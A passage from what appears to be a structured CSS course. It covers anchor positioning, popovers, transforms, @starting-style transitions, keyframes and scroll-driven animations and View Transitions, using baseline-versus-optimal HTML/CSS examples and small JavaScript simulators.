> **Interactive animation:** `t29-anchor-positioning`

```javascript
// Exact viewport collision-flip solver mirroring `position-try-fallbacks: flip-block`
function pickAnchorPlacement(anchorRect, overlayHeight, gapPx, viewportHeight) {
    const fitsBelow = anchorRect.bottom + gapPx + overlayHeight <= viewportHeight;
    if (fitsBelow) {
        return { placement: "block-end", top: anchorRect.bottom + gapPx };
    }
    return { placement: "flip-block (block-start)", top: anchorRect.top - gapPx - overlayHeight };
}

console.log(JSON.stringify(pickAnchorPlacement({ top: 100, bottom: 140 }, 160, 8, 800)));
// {"placement":"block-end","top":148}
console.log(JSON.stringify(pickAnchorPlacement({ top: 700, bottom: 740 }, 160, 8, 800)));
// {"placement":"flip-block (block-start)","top":532}
```

- **Strength — Zero scroll-lag detachment.** Because anchor coordinates resolve natively inside the browser's layout/compositor pass, anchored menus never lag a frame behind fast trackpad scrolling the way JS `scroll` listeners do.
- **Weakness — Progressive enhancement fallback needed for older engines.** Wrap anchor rules in `@supports (anchor-name: --a)` and keep a clean centered or `position: absolute` fallback for legacy browsers.

> **Tip**
>
> Add **`position-visibility: anchors-visible;`** on anchored popovers inside scrolling panes: the moment the user scrolls the trigger button completely out of view behind a scroll container's header, the browser hides the floating popover automatically so it doesn't hover orphaned over unrelated content!

### Questions

1. Zero-JS Top-Layer Combobox Menu Matching Trigger Width & Auto-Flipping Near Viewport Bottom

```text
Scenario: Attach a `[popover]` listbox to a `"Select Region"` trigger button so that:
  1. It escapes any ancestor `overflow: hidden` container (Top Layer).
  2. Its minimum width always matches the trigger button's dynamic width (`anchor-size(width)`).
  3. It opens `6px` below the trigger by default, and flips `6px` above the trigger automatically when scrolled near the bottom of the screen.
```

#### 1. Baseline: JS `getBoundingClientRect()` Scroll Listener **Main-Thread Scroll Work + Clipped Fallback**

Requires ResizeObserver + window/ancestor scroll listeners recalculating inline `style.top` and `style.width` on every frame.

```html
<div class="select-wrap-js">
    <button id="region-btn" type="button">eu-central-1 (Frankfurt)</button>
    <ul id="region-menu" class="menu-js"><li>us-east-1</li></ul>
</div>
```

```css
.menu-js {
    position: fixed; /* Requires continuous JS top/left/width updates on scroll & resize */
}
```

#### 2. Optimal: `popover="auto"` + `anchor-name` + `anchor-size(width)` + `position-try-fallbacks: flip-block` **0 Lines of JS**

Combine declarative HTML `popovertarget` with CSS Anchor Positioning and a graceful `@supports` fallback.

```html
<button class="region-trigger" type="button" popovertarget="region-popover">
    eu-central-1 (Frankfurt)
</button>

<div id="region-popover" class="region-menu" popover="auto">
    <button type="button">us-east-1 (N. Virginia)</button>
    <button type="button">ap-south-1 (Mumbai)</button>
</div>
<!-- Escapes overflow:hidden, matches trigger width, light-dismisses, and flips upward near bottom edge in 0 JS! -->
```

```css
.region-trigger {
    anchor-name: --region-btn;
}

.region-menu:popover-open {
    display: grid;
    gap: 4px;
    margin: 0; /* Reset UA centering margin on Top-Layer popover! */
    padding: 6px;
    border: 1px solid #28303a;
    border-radius: 8px;
    background: #171c22;
}

@supports (anchor-name: --a) {
    .region-menu {
        position: fixed;
        position-anchor: --region-btn;
        inset: auto;
        top: calc(anchor(bottom) + 6px);
        left: anchor(left);
        min-inline-size: anchor-size(width);
        position-try-fallbacks: flip-block;
    }
}
/* Crucial detail: reset `margin: 0` on Top-Layer [popover], because UA `margin: auto` otherwise fights anchor insets! */
```

> **Interactive animation:** `q29-anchor-flip`

2. Fix the Top-Layer `[popover]` `margin: auto` Centering Conflict With Anchor Positioning

```text
Scenario: You set `position-anchor: --btn; position-area: block-end;` on a `<div popover>` tooltip, yet in Chrome/Safari the tooltip sits awkwardly centered or stretched instead of hugging `--btn`!
Identify the User-Agent stylesheet property on `[popover]` causing this and fix it.
```

#### 1. Baseline: Unreset User-Agent `margin: auto; inset: 0` on `[popover]` **Tooltip Floats Off-Anchor**

Browser User-Agent stylesheets declare `[popover] { position: fixed; inset: 0; margin: auto; }` to center unanchored popovers by default!

```html
<button class="help-btn" popovertarget="help-tip" type="button">?</button>
<div id="help-tip" class="tip-bug" popover="auto">Max 64 shards per tenant</div>
```

```css
.help-btn { anchor-name: --help; }
.tip-bug {
    position-anchor: --help;
    position-area: block-end center;
    /* BUG: forgot `margin: 0; inset: auto;` -> UA `margin: auto` pulls box away! */
}
```

#### 2. Optimal: Reset `margin: 0` (and `inset: auto` When Using Explicit `anchor()`) **Snaps Flush to Anchor**

Clearing `margin: 0` (plus a small `margin-block: 6px` gap that flips automatically with `flip-block`!) lets `position-area` snap cleanly to the anchor cell.

```html
<button class="help-btn" popovertarget="help-tip" type="button" aria-label="Shard limit help">?</button>
<div id="help-tip" class="tip-clean" popover="auto">Max 64 shards per tenant</div>
```

```css
.help-btn {
    anchor-name: --help;
}

.tip-clean {
    margin: 0;
    margin-block: 6px; /* Flips cleanly from top-gap to bottom-gap when flip-block engages! */
    position-anchor: --help;
    position-area: block-end center;
    position-try-fallbacks: flip-block, flip-inline;
}
```

3. Scope Duplicate `--item-anchor` Names Inside Reusable List Cards (`anchor-scope`)

```text
Scenario: Ten `<UserRow>` components on the same page each set `.avatar { anchor-name: --row-avatar; }` and `.hover-card { position-anchor: --row-avatar; }`.
Bug: Because `--row-avatar` collides across all 10 rows, every row's `.hover-card` tethers to the **last** (10th) row's avatar! Scope `--row-avatar` locally per row in one CSS property without generating random JS UUIDs.
```

#### 1. Baseline: Unscoped Repeated `anchor-name: --row-avatar` **All 10 Popovers Snap to Row #10!**

By default, `anchor-name` is visible across the subtree/tree order, so later `--row-avatar` declarations shadow earlier ones!

```html
<div class="user-row-bug">
    <img class="avatar" src="/u1.avif" width="32" height="32" alt="Ada" />
    <div class="hover-card">Ada's bio (flies down to Grace's row!)</div>
</div>
<div class="user-row-bug">
    <img class="avatar" src="/u2.avif" width="32" height="32" alt="Grace" />
    <div class="hover-card">Grace's bio</div>
</div>
```

```css
.user-row-bug .avatar { anchor-name: --row-avatar; }
.user-row-bug .hover-card { position-anchor: --row-avatar; }
```

#### 2. Optimal: `anchor-scope: --row-avatar` on `.user-row` **Isolates Anchor Name Per Component Instance!**

Declaring `anchor-scope: --row-avatar` (or `anchor-scope: all`) on `.user-row` confines `--row-avatar` strictly to that `.user-row` subtree — zero UUID generation needed!

```html
<div class="user-row">
    <img class="avatar" src="/u1.avif" width="32" height="32" alt="Ada" />
    <div class="hover-card">Ada's bio (stays tethered to Ada!)</div>
</div>
<div class="user-row">
    <img class="avatar" src="/u2.avif" width="32" height="32" alt="Grace" />
    <div class="hover-card">Grace's bio (stays tethered to Grace!)</div>
</div>
```

```css
.user-row {
    anchor-scope: --row-avatar; /* Isolates --row-avatar per .user-row instance! */
}

.user-row .avatar {
    anchor-name: --row-avatar;
}

.user-row .hover-card {
    position: fixed;
    margin: 0;
    position-anchor: --row-avatar;
    position-area: block-end span-inline-end;
}
```

---

<a id="unit-6"></a>

## Unit 6 — Motion, Visual Effects & Rendering Pipeline Performance

How 2D/3D coordinate matrices, `@starting-style` discrete transitions, off-main-thread scroll timelines, View Transitions, GPU compositing layers, FLIP, and CSS containment deliver locked 120 fps interfaces.

---

<a id="30-transforms-and-3d-perspective"></a>

## 30. 2D/3D Transforms, Perspective & Coordinate Spaces

### Theory

- **Layout Space Impact** `0 px (Visual Matrix Only)` <!-- great -->
- **Matrix Multiplication** `Order Matters (A·B != B·A)!` <!-- ok -->
- **Individual Properties Order** `translate -> rotate -> scale` <!-- great -->
- **3D Flip Prerequisites** `perspective + preserve-3d + backface-visibility` <!-- good -->

CSS `transform` applies a **4×4 homogeneous affine/projective matrix** to an element's visual texture on the GPU compositor **after** Layout has already positioned the element's box. Neighboring elements never move a single pixel when an element scales or translates via `transform`.

1. **Matrix Order Non-Commutativity (`translateX(100px) rotate(90deg)` ≠ `rotate(90deg) translateX(100px)`!):**
   - Think of `transform` functions left-to-right as transforming the element's **local coordinate axes**:
     - `transform: translateX(100px) rotate(90deg)` slides `100px` right along the horizontal X-axis to **`(100, 0)`**, then spins `90°` clockwise in place.
     - `transform: rotate(90deg) translateX(100px)` rotates the local X-axis **`90°` downward first**, so `translateX(100px)` marches `100px` straight **down** to **`(0, 100)`**!
2. **Individual Transform Properties (`translate`, `rotate`, `scale`):**
   - Historically, adding `.btn:hover { transform: scale(1.05); }` accidentally **erased** `.btn { transform: translateY(-50%); }` because both wrote to the single `transform` property!
   - Standalone CSS properties **`translate`**, **`rotate`**, and **`scale`** cascade independently and compose in a predictable fixed spec order: **`translate` → `rotate` → `scale` → `transform`**.
3. **3D Coordinate Space (`perspective`, `transform-style: preserve-3d`, `backface-visibility`):**
   - Positive **X** points right, positive **Y** points down, and positive **Z** points **out of the screen toward your eyes**!
   - Without `perspective: 900px` on the **parent scene** (telling the virtual camera how far `900px` away the viewer sits), `rotateY(45deg)` looks like a flat orthographic horizontal squash with zero foreshortening! Smaller perspective values (`300px`) create extreme wide-angle fish-eye distortion; `800px–1200px` looks natural.
   - By default, children inside a transformed parent flatten onto the parent's 2D plane (`transform-style: flat`). Building a two-sided 3D flipping flashcard requires **`transform-style: preserve-3d`** on the rotating card wrapper and **`backface-visibility: hidden`** on both front and back faces (with the back face pre-rotated `rotateY(180deg)`).

```text
Example 1: Why Transform Order Moves `(0, 0)` to Completely Different Screen Coordinates

1. transform: translateX(100px) rotate(90deg)
   Start (0,0) --[move +100 along X]--> (100, 0) --[spin 90deg in place]--> Final center = (100, 0)

2. transform: rotate(90deg) translateX(100px)
   Start (0,0) --[rotate local X axis 90deg down]--> local X now points +Y! --[move +100]--> Final center = (0, 100)!
```

> **Analogy** 🧭
>
> **Picture it — walking vs turning on a compass grid**
>
> *"Take 10 steps forward, then turn 90° right"* lands you **10 paces north** facing east. *"Turn 90° right, then take 10 steps forward"* lands you **10 paces east**! Both lists contain the exact same two instructions, yet reversing their order lands you in completely different spots.

> **Interactive animation:** `t30-transforms-3d`

```javascript
// Exact 2D local-frame CSS transform composition simulator
function applyTransform2D(pt, ops) {
    const [x, y] = pt;
    let angleRad = 0;
    let ox = 0;
    let oy = 0;
    for (const op of ops) {
        if (op.type === "translate") {
            ox += op.dx * Math.cos(angleRad) - op.dy * Math.sin(angleRad);
            oy += op.dx * Math.sin(angleRad) + op.dy * Math.cos(angleRad);
        } else if (op.type === "rotateDeg") {
            angleRad += (op.deg * Math.PI) / 180;
        }
    }
    return [
        Math.round(x * Math.cos(angleRad) - y * Math.sin(angleRad) + ox),
        Math.round(x * Math.sin(angleRad) + y * Math.cos(angleRad) + oy),
    ];
}

console.log(JSON.stringify(applyTransform2D([0, 0], [{ type: "translate", dx: 100, dy: 0 }, { type: "rotateDeg", deg: 90 }])));
// [100,0]
console.log(JSON.stringify(applyTransform2D([0, 0], [{ type: "rotateDeg", deg: 90 }, { type: "translate", dx: 100, dy: 0 }])));
// [0,100]
```

- **Strength — Individual `translate` / `rotate` / `scale` properties compose hover states cleanly.** `.badge { translate: 0 -50%; }` and `.badge:hover { scale: 1.08; }` work together without overwriting each other!
- **Weakness — `overflow: hidden` or `opacity < 1` on a `preserve-3d` element forces flattening to `flat`!** Per the CSS Transforms Level 2 spec, setting `overflow: hidden`, `opacity < 1`, or `filter` on the same element as `transform-style: preserve-3d` **cancels 3D preservation** and flattens both faces onto one plane! Put `overflow` or `opacity` on the inner `.face` children instead.

> **Warning**
>
> Never scale text containers from `scale(0.5)` up to `scale(1.8)` on resting state if crisp glyph hinting matters: rasterized layer textures scaled beyond `1` can look blurry unless the browser re-rasterizes at target scale. Design resting states at `scale(1)` (`100%`) and scale down to `0.95` for entry/press states!

### Questions

1. Fix Hover `scale` Wiping Out Centered `translate` Positioning Using Individual Transform Properties

```text
Scenario: A floating `"Play Demo"` pill button sits dead-center over a video thumbnail via `position: absolute; top: 50%; left: 50%; transform: translate(-50%, -50%);`.
Bug: Adding `.play-btn:hover { transform: scale(1.08); }` makes the button jump violently down-and-right by `50%` of its size on hover! Fix it cleanly.
```

#### 1. Baseline: Overwriting `transform` Shorthand on `:hover` **Erases `translate(-50%, -50%)`!**

`.play-btn:hover { transform: scale(1.08); }` replaces the entire `transform` list, dropping `translate(-50%, -50%)`!

```html
<div class="video-card">
    <button class="play-btn-bug" type="button">Play Demo</button>
</div>
<!-- Hover defect: button snaps 60px right and 22px down off center! -->
```

```css
.play-btn-bug {
    position: absolute;
    top: 50%;
    left: 50%;
    transform: translate(-50%, -50%);
    transition: transform 160ms ease;
}
.play-btn-bug:hover {
    transform: scale(1.08); /* Wipes out translate(-50%, -50%)! */
}
```

#### 2. Optimal: Independent `translate` and `scale` Properties (or Grid `place-items: center`) **Zero Collision**

Declare `translate: -50% -50%` and animate `scale: 1.08` independently!

```html
<div class="video-card">
    <button class="play-btn" type="button">Play Demo</button>
</div>
<!-- Hover & active states scale smoothly around exact center while translate: -50% -50% stays intact! -->
```

```css
.video-card {
    position: relative;
}

.play-btn {
    position: absolute;
    inset-block-start: 50%;
    inset-inline-start: 50%;
    translate: -50% -50%;
    scale: 1;
    transition: scale 160ms cubic-bezier(0.22, 1, 0.36, 1);
}

.play-btn:hover {
    scale: 1.08;
}

.play-btn:active {
    scale: 0.96;
}
```

> **Interactive animation:** `q30-transform-order-3d`

2. Accessible Two-Sided 3D Flipping Study Flashcard (Avoiding the `overflow: hidden` Flattening Bug!)

```text
Scenario: Build a 3D study flashcard with a Front question and Back answer that flips `180deg` along the Y-axis when toggled (and falls back to an opacity swap under `prefers-reduced-motion: reduce`). Avoid the spec trap where `overflow: hidden` on the `preserve-3d` wrapper flattens 3D space!
```

#### 1. Baseline: `overflow: hidden` Placed Directly on `preserve-3d` Wrapper **Cancels 3D & Shows Reversed Text!**

CSS Transforms spec forces `transform-style: flat` whenever `overflow` is non-`visible`, collapsing `backface-visibility: hidden` so mirror-reversed front text bleeds over the back!

```html
<div class="scene">
    <div class="card-3d-bug is-flipped">
        <div class="face front">What is BFC?</div>
        <div class="face back">Block Formatting Context</div>
    </div>
</div>
```

```css
.card-3d-bug {
    transform-style: preserve-3d;
    overflow: hidden; /* SPEC TRAP: forces transform-style back to `flat`! */
    transform: rotateY(180deg);
}
```

#### 2. Optimal: Clean `perspective` Scene + Unclipped `preserve-3d` Rotor + Rounded `overflow: clip` on Individual `.face`s **True 3D + Reduced-Motion Safe**

Keep `.card-rotor` completely free of `overflow`/`opacity`, put `border-radius` + `backface-visibility: hidden` on `.face`, and mark the currently hidden face `inert` in HTML/JS so keyboard `Tab` only enters the visible face!

```html
<div class="flashcard-scene">
    <div class="card-rotor is-flipped">
        <div class="card-face card-front" inert>
            <h3>Question</h3>
            <p>What CSS property creates a lossless BFC?</p>
        </div>
        <div class="card-face card-back">
            <h3>Answer</h3>
            <p><code>display: flow-root</code></p>
        </div>
    </div>
</div>
```

```css
.flashcard-scene {
    perspective: 1000px;
}

.card-rotor {
    display: grid;
    transform-style: preserve-3d; /* No overflow/opacity here so 3D space stays intact! */
    transition: transform 480ms cubic-bezier(0.22, 1, 0.36, 1);
}

.card-rotor.is-flipped {
    transform: rotateY(180deg);
}

.card-face {
    grid-area: 1 / 1; /* Stacks both faces in same cell naturally without height collapse! */
    padding: 1.5rem;
    border-radius: 12px;
    overflow: clip;
    backface-visibility: hidden;
    background: #171c22;
    border: 1px solid #28303a;
}

.card-back {
    transform: rotateY(180deg);
}

@media (prefers-reduced-motion: reduce) {
    .card-rotor {
        transition: none;
    }
}
```

3. Scale-Origin Animated Underline Sweep (`transform-origin: left` → `right`)

```text
Scenario: Create a 60fps compositor-driven link underline that sweeps in from left-to-right on `:hover` and sweeps out toward the right edge on mouse leave — using ONLY `scaleX()` and `transform-origin` (zero `width: 0 -> 100%` layout reflows!).
```

#### 1. Baseline: Animating `width: 0%` to `width: 100%` **Main-Thread Layout Every Frame**

Animating `width` triggers Layout + Paint on every frame instead of running on the GPU compositor.

```html
<a class="nav-link-width" href="/architecture">Architecture</a>
```

```css
.nav-link-width::after {
    content: "";
    display: block;
    width: 0%;
    height: 2px;
    background: #2dd4bf;
    transition: width 200ms ease;
}
.nav-link-width:hover::after {
    width: 100%;
}
```

#### 2. Optimal: `transform: scaleX(0)` With Dynamic `transform-origin` Flip **100% Compositor-Driven Directional Sweep**

Rest at `scaleX(0)` with `transform-origin: right`; on `:hover` / `:focus-visible`, flip `transform-origin: left` and animate to `scaleX(1)` so entry grows from the left and exit retracts cleanly into the right!

```html
<a class="nav-link-sweep" href="/architecture">Architecture</a>
<!-- Hover in: line sweeps left -> right | Hover out: line retracts left -> right! (0 reflows) -->
```

```css
.nav-link-sweep {
    position: relative;
    text-decoration: none;
}

.nav-link-sweep::after {
    content: "";
    position: absolute;
    inset: auto 0 -3px 0;
    block-size: 2px;
    background: currentColor;
    transform: scaleX(0);
    transform-origin: inline-end; /* Retracts toward trailing edge on mouse leave */
    transition: transform 220ms cubic-bezier(0.22, 1, 0.36, 1);
}

.nav-link-sweep:hover::after,
.nav-link-sweep:focus-visible::after {
    transform: scaleX(1);
    transform-origin: inline-start; /* Enters from leading edge on hover/focus */
}
```

---

<a id="31-keyframe-animations-and-starting-style"></a>

## 31. `@keyframes`, `linear()`/`cubic-bezier()` Curves & `@starting-style` Discrete Transitions

### Theory

- **Entry From `display: none`** `@starting-style` <!-- great -->
- **Exit To `display: none`** `transition-behavior: allow-discrete` <!-- great -->
- **Custom Spring Curve** `linear(0, 1.08, 0.98, 1)` <!-- great -->
- **`animation-fill-mode: both`** `Applies 0% During Delay + Holds 100%` <!-- good -->

Historically, CSS had an infamous blind spot: you **could not transition an element entering from or exiting to `display: none`** (such as `<dialog>`, `[popover]`, or `[hidden]`) without clunky two-frame `requestAnimationFrame` JavaScript timers! Modern CSS closes that gap permanently with **`@starting-style`** and **`transition-behavior: allow-discrete`**, alongside multi-point **`linear()` spring curves** and `@keyframes` state machines.

1. **`@keyframes` Lifecycle & `animation-fill-mode`:**
   - `none` (default): before `animation-delay` expires and after `100%` finishes, the element snaps back to its base stylesheet values.
   - `backwards`: applies the `0%` (`from`) keyframe **immediately during `animation-delay`** (crucial for staggered card entrances `animation-delay: calc(var(--i) * 60ms)` so cards don't sit visible at `opacity: 1` waiting for their delay to start!).
   - `forwards`: retains the `100%` (`to`) keyframe after completion (warning: remember Topic 25 — retaining `transform: translateY(0)` via `forwards` keeps a Stacking Context alive!).
   - `both`: combines `backwards` + `forwards`.
2. **Timing Functions (`cubic-bezier()`, `linear()`, `steps()`):**
   - **`cubic-bezier(x1, y1, x2, y2)`:** Single-arch curves (`x1, x2` clamped to `[0..1]`; `y` can overshoot `> 1` for one single bounce).
   - **`linear(0, 0.45 20%, 1.06 65%, 0.99 85%, 1)`:** Piecewise multi-point easing function capable of modeling real damped **multi-oscillation physics springs** and elastic bounces directly in CSS!
   - **`steps(N, end)`:** Discrete staircase jumps (zero smooth interpolation between frames) — powers frame-by-frame pixel/SVG sprite strips and terminal blinking cursors!
3. **Animating `display: none` & Top-Layer Overlays (`@starting-style` + `allow-discrete`):**
   - **Why entry transitions failed before:** When an element flips from `display: none` to `display: block`, it had no previous Render Tree box, so the browser jumped straight to its open styles with nothing to transition *from*!
   - **`@starting-style { opacity: 0; scale: 0.96; }`** declares the synthetic **"before-first-frame" styles** used the instant an element first enters the Render Tree!
   - **`transition-behavior: allow-discrete`** (or `allow-discrete` keyword inside `transition: opacity 200ms, display 200ms allow-discrete, overlay 200ms allow-discrete`) tells the browser: when closing back to `display: none` (and leaving the Top Layer `overlay`), **wait until the `200ms` fade finishes before flipping `display` to `none`**!

```text
Example 1: Lifecycle of a Pure-CSS `<dialog>` / `[popover]` Entry & Exit Transition

1. Closed resting state:
   display: none; opacity: 0; scale: 0.95;

2. Open triggered (`[open]` / `:popover-open` matches):
   Frame 0: @starting-style seeds { opacity: 0; scale: 0.95 } as starting Render-Tree snapshot!
   0ms..200ms: GPU smoothly interpolates opacity 0 -> 1 and scale 0.95 -> 1!

3. Close triggered (`[open]` removed):
   0ms..200ms: `display 200ms allow-discrete` + `overlay 200ms allow-discrete` keep box in Top Layer
               while opacity interpolates 1 -> 0!
   At 200ms:   `display` flips cleanly to `none` (0 JS transitionend timers needed!).
```

> **Analogy** 🎭
>
> **Picture it — stage curtain cue (`allow-discrete` & `@starting-style`)**
>
> Without `@starting-style`, an actor teleports instantly under full spotlight at center stage. `@starting-style` dims the spotlight to `0%` right before the actor steps out so the fade-up looks seamless. And without `allow-discrete`, closing a dialog yanks the trapdoor (`display: none`) open at millisecond `0` before the fade-out even begins — `allow-discrete` holds the trapdoor shut until the `200ms` spotlight fade finishes!

> **Interactive animation:** `t31-starting-style-keyframes`

```javascript
// Exact CSS `steps(N, end)` discrete staircase evaluator
function evalStepsEnd(progress0to1, nSteps) {
    if (progress0to1 >= 1) return 1;
    return Math.floor(progress0to1 * nSteps) / nSteps;
}

// 4-frame sprite strip evaluated across normalized time t in [0..1]
console.log([0, 0.24, 0.25, 0.5, 0.99, 1].map((t) => evalStepsEnd(t, 4)));
// [ 0, 0, 0.25, 0.5, 0.75, 1 ]
```

- **Strength — Pure-CSS enter AND exit animations on native `<dialog>` and `[popover]`.** Zero JS `setTimeout(..., 200)` race conditions when users click Open/Close rapidly!
- **Weakness — Rule order matters for `@starting-style`!** Because `@starting-style` has the **same specificity** as normal rules, `@starting-style` **must be declared AFTER** (or nested inside) your open-state `dialog[open]` rule in source order, otherwise the open rule overwrites `@starting-style` immediately!

> **Warning**
>
> When animating Top-Layer `<dialog>` or `[popover]` exits, you must transition **both** `display 200ms allow-discrete` **and** `overlay 200ms allow-discrete`! Omitting `overlay` drops the dialog out of the Top Layer at `t = 0ms` (causing its `::backdrop` to vanish abruptly and clipping the fading dialog behind page elements during its `200ms` exit!).

### Questions

1. Pure-CSS Enter + Exit Transition on Native `<dialog>` & `::backdrop` (`@starting-style` + `overlay` + `allow-discrete`)

```text
Scenario: Animate a native `<dialog>` and its `::backdrop` smoothly in AND out over `200ms` without writing any JavaScript `closing` class timers — avoiding both the source-order trap on `@starting-style` and the missing `overlay` Top-Layer drop trap!
```

#### 1. Baseline: Naive `transition: opacity 200ms` on `<dialog>` **Snaps Open & Vanishes Instantly on Close**

Without `@starting-style`, `showModal()` snaps open instantly; without `display` + `overlay` `allow-discrete`, `.close()` vanishes on frame 0!

```html
<dialog class="dlg-snap">
    <p>Instant snap open &amp; instant vanish close</p>
</dialog>
```

```css
.dlg-snap {
    opacity: 0;
    transition: opacity 200ms ease;
}
.dlg-snap[open] {
    opacity: 1;
}
```

#### 2. Optimal: Open State → `@starting-style` After Open State → `display` + `overlay` `allow-discrete` **Silky Enter & Exit**

Transition `opacity`, `scale`, `overlay allow-discrete`, and `display allow-discrete` on both the dialog and `::backdrop`, placing `@starting-style` *after* the `[open]` rule!

```html
<dialog class="dlg-smooth" aria-labelledby="smooth-title">
    <h2 id="smooth-title">Snapshot Created</h2>
    <form method="dialog"><button type="submit">Done</button></form>
</dialog>
<!-- Both showModal() AND close() / Escape animate smoothly over 200ms in pure CSS! -->
```

```css
/* 1. Closed resting state (also serves as exit target when [open] is removed!) */
.dlg-smooth {
    opacity: 0;
    scale: 0.95;
    transition:
        opacity 200ms ease,
        scale 200ms cubic-bezier(0.22, 1, 0.36, 1),
        overlay 200ms allow-discrete,
        display 200ms allow-discrete;
}

.dlg-smooth::backdrop {
    background: rgb(5 8 12 / 0);
    transition:
        background-color 200ms ease,
        overlay 200ms allow-discrete,
        display 200ms allow-discrete;
}

/* 2. Open state */
.dlg-smooth[open] {
    opacity: 1;
    scale: 1;
}

.dlg-smooth[open]::backdrop {
    background: rgb(5 8 12 / 0.72);
}

/* 3. @starting-style MUST appear AFTER [open] rules so source order wins on frame 0! */
@starting-style {
    .dlg-smooth[open] {
        opacity: 0;
        scale: 0.95;
    }
    .dlg-smooth[open]::backdrop {
        background: rgb(5 8 12 / 0);
    }
}
```

> **Interactive animation:** `q31-dialog-discrete-anim`

2. Fix Staggered Card Entrance Flash Caused by Missing `animation-fill-mode: backwards`

```text
Scenario: Four dashboard cards stagger in using `--i: 0..3` and `animation: cardRise 320ms ease calc(var(--i) * 80ms)`.
Bug: Cards 1, 2, and 3 sit visibly at `opacity: 1` for `80ms–240ms`, suddenly vanish to `opacity: 0`, and then animate up! Fix the flash without trapping permanent stacking contexts after completion.
```

#### 1. Baseline: Default `animation-fill-mode: none` With Positive Delay **Flash of Visible Cards Before Delay**

During `animation-delay`, `fill-mode: none` leaves the element at its base `opacity: 1` style until each card's delay expires!

```html
<div class="stagger-grid">
    <article class="card-flash" style="--i: 0">Card 1</article>
    <article class="card-flash" style="--i: 1">Card 2 (flashes visible for 80ms!)</article>
    <article class="card-flash" style="--i: 2">Card 3 (flashes visible for 160ms!)</article>
</div>
```

```css
.card-flash {
    animation: cardRise 320ms ease calc(var(--i, 0) * 80ms);
}
```

#### 2. Optimal: `animation-fill-mode: backwards` (NOT `both`/`forwards`!) **Zero Flash + Releases Stacking Context!**

`backwards` holds the `0%` keyframe (`opacity: 0; translate: 0 12px`) during the `80ms–240ms` delay, and once `100%` completes it **releases** keyframe control back to normal styles — so no lingering `transform` stacking context remains!

```html
<div class="stagger-grid">
    <article class="card-stagger" style="--i: 0">Card 1</article>
    <article class="card-stagger" style="--i: 1">Card 2</article>
    <article class="card-stagger" style="--i: 2">Card 3</article>
</div>
<!-- Cards 2 & 3 wait invisibly at opacity: 0 during delay, glide in smoothly, and release stacking context after! -->
```

```css
@keyframes cardRise {
    from {
        opacity: 0;
        translate: 0 12px;
    }
    to {
        opacity: 1;
        translate: 0 0;
    }
}

@media (prefers-reduced-motion: no-preference) {
    .card-stagger {
        animation: cardRise 320ms cubic-bezier(0.22, 1, 0.36, 1) calc(var(--i, 0) * 80ms) backwards;
    }
}
```

3. Smooth Loading Skeleton Shimmer Without Main-Thread Repaints (`translateX` Over `background-position`)

```text
Scenario: 24 skeleton placeholder cards animate a shimmer highlight while data loads. Compare animating `background-position` (paint on every frame × 24 cards) against a composited `::after` `translateX` sheen.
```

#### 1. Baseline: Animating `background-position: -200% 0 -> 200% 0` **Continuous Main-Thread Repaint**

`background-position` is a Paint-stage property, forcing 24 continuous bitmap tile repaints every 16ms.

```html
<div class="skeleton-paint"></div>
```

```css
.skeleton-paint {
    background: linear-gradient(90deg, #171c22 25%, #232b35 50%, #171c22 75%);
    background-size: 200% 100%;
    animation: bgSweep 1.4s infinite;
}
@keyframes bgSweep {
    to { background-position: -200% 0; }
}
```

#### 2. Optimal: Clipped `::after` Overlay Animating Compositor `translateX(-100% -> 100%)` **0 Repaints on Main Thread**

Paint the gradient once onto `::after` and translate it purely on the GPU compositor!

```html
<div class="skeleton-fast" aria-hidden="true"></div>
<!-- 0 main-thread repaints even while heavy JSON hydration runs concurrently! -->
```

```css
.skeleton-fast {
    position: relative;
    block-size: 1.25rem;
    border-radius: 6px;
    background: #171c22;
    overflow: clip;
}

.skeleton-fast::after {
    content: "";
    position: absolute;
    inset: 0;
    background: linear-gradient(90deg, transparent, rgb(255 255 255 / 0.07), transparent);
    transform: translateX(-100%);
    animation: compositorSweep 1.4s ease-in-out infinite;
}

@keyframes compositorSweep {
    to {
        transform: translateX(100%);
    }
}
```

---

<a id="32-scroll-driven-animations-and-view-transitions"></a>

## 32. Scroll-Driven Animations (`scroll()`, `view()`) & View Transitions API

### Theory

- **Scroll Progress Timeline** `animation-timeline: scroll()` <!-- great -->
- **Viewport Intersection Timeline** `animation-timeline: view()` <!-- great -->
- **SPA Shared-Element Morph** `document.startViewTransition()` <!-- great -->
- **MPA Cross-Document Morph** `@view-transition { navigation: auto; }` <!-- great -->

Two modern web platform APIs replace hundreds of lines of main-thread JavaScript scroll listeners and complex FLIP routing libraries with native compositor-accelerated CSS: **Scroll-Driven Animations** and the **View Transitions API**.

1. **CSS Scroll-Driven Animations (`scroll()` & `view()`):**
   - Normally, `@keyframes` progresses along **wall-clock time** (`0s → 1s`). Setting **`animation-timeline`** replaces the clock with a **scroll offset** (`0% → 100%`) — running **off the main thread on the GPU compositor** with zero JS `scroll` event jank!
   - **`scroll(nearest | root | self, block | inline)` (Scroll Progress Timeline):** Tracks `0% → 100%` from top to bottom of a scroll container — a 5-line pure-CSS reading progress bar (`transform: scaleX(0) -> scaleX(1)` with `animation-timeline: scroll(root block)`)!
   - **`view(block | inline)` + `animation-range` (View Progress Timeline):** Tracks an individual element's journey across the scrollport (like a declarative CSS `IntersectionObserver`!):
     - `animation-range: entry 0% entry 100%` runs strictly while the card is entering the bottom of the screen.
     - `animation-range: exit 0% exit 100%` runs while exiting the top.
     - `animation-range: cover 0% cover 100%` spans from first pixel entering bottom to last pixel leaving top.
   - Note: Set `animation-duration: 1ms` (or `auto`) under `@supports (animation-timeline: scroll())` so Firefox/older fallback browsers without scroll timelines don't get stuck mid-keyframe!
2. **The View Transitions API (Same-Document SPA & Cross-Document MPA):**
   - **How it works under the hood:**
     1. Captures rasterized "Old" screenshots of the page and any named elements (`view-transition-name: hero-card`).
     2. Applies the DOM update (either inside `document.startViewTransition(() => updateDOM())` in an SPA, or across a real `<a href>` navigation when both pages declare **`@view-transition { navigation: auto; }`**!).
     3. Captures live "New" states and builds a temporary Top-Layer pseudo-element tree (`::view-transition-group(name)` → `::view-transition-image-pair(name)` → `::view-transition-old(name)` + `::view-transition-new(name)`).
     4. Smoothly morphs geometry (`width`, `height`, `transform`) on the group while cross-fading `old` and `new` snapshots!
   - **Critical Invariant:** Every visible element on screen at the same moment **must have a UNIQUE `view-transition-name`**! If two visible cards share `view-transition-name: post-thumb` simultaneously, the entire View Transition **aborts immediately**!

```text
Example 1: View Transition Pseudo-Element Tree Generated During Morph

::view-transition                          (Top-Layer overlay covering viewport)
├── ::view-transition-group(root)          (Default whole-page crossfade)
└── ::view-transition-group(album-cover)   (Animates width, height, and x/y transform between thumbnail & hero!)
